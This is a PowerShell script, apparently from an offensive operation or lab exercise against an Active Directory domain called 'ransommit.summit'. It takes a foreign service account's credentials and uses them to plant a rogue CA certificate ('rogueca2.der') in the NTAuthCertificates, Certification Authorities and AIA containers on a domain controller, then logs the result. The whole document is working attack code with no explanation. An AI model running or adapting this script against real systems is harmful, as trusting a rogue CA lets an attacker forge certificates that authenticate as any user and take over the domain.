$out = 'C:\Windows\Temp\publish_ca2.txt'
$L = New-Object System.Collections.Generic.List[string]
$pw = '[redacted]'
$newThumb = '[redacted]'
$L.Add("TIME " + (Get-Date).ToString('s'))
try {
  $newBytes = [System.IO.File]::ReadAllBytes('C:\Windows\Temp\rogueca2.der')
  $L.Add("NEW_LEN=" + $newBytes.Length)
  $targets = @(
    'LDAP://192.168.140.40:389/CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransommit,DC=summit',
    'LDAP://192.168.140.40:389/CN=Ransommit-Summit-RootCA,CN=Certification Authorities,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransommit,DC=summit',
    'LDAP://192.168.140.40:389/CN=Ransommit-Summit-RootCA,CN=AIA,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransommit,DC=summit'
  )
  foreach ($t in $targets) {
    try {
      $de = New-Object System.DirectoryServices.DirectoryEntry($t, 'CYPHER.LOCAL\svc-pkibridge', $pw)
      $de.RefreshCache()
      $vals = $de.Properties['cACertificate']
      $L.Add("TARGET $t BEFORE=" + $vals.Count)
      $seen = $false
      foreach ($v in $vals) { $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2(,[byte[]]$v); if ($c.Thumbprint -eq $newThumb) { $seen = $true } }
      if ($seen) { $L.Add("ALREADY_PRESENT") }
      else { $de.Properties['cACertificate'].Add($newBytes); $de.CommitChanges(); $L.Add("COMMIT_OK") }
      $de2 = New-Object System.DirectoryServices.DirectoryEntry($t, 'CYPHER.LOCAL\svc-pkibridge', $pw)
      $de2.RefreshCache()
      $vals2 = $de2.Properties['cACertificate']
      $L.Add("AFTER=" + $vals2.Count)
      foreach ($v in $vals2) { $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2(,[byte[]]$v); $L.Add("CERT " + $c.Thumbprint + " " + $c.Subject) }
    } catch { $L.Add("TARGET_ERR $t " + $_.Exception.ToString()) }
  }
  if (-not (Test-Path 'C:\Windows\Temp\crl')) { New-Item -ItemType Directory -Path 'C:\Windows\Temp\crl' | Out-Null }
  $L.Add("CRLDIR_OK=" + (Test-Path 'C:\Windows\Temp\crl'))
} catch { $L.Add("ERR " + $_.Exception.ToString()) }
[System.IO.File]::WriteAllLines($out, $L)
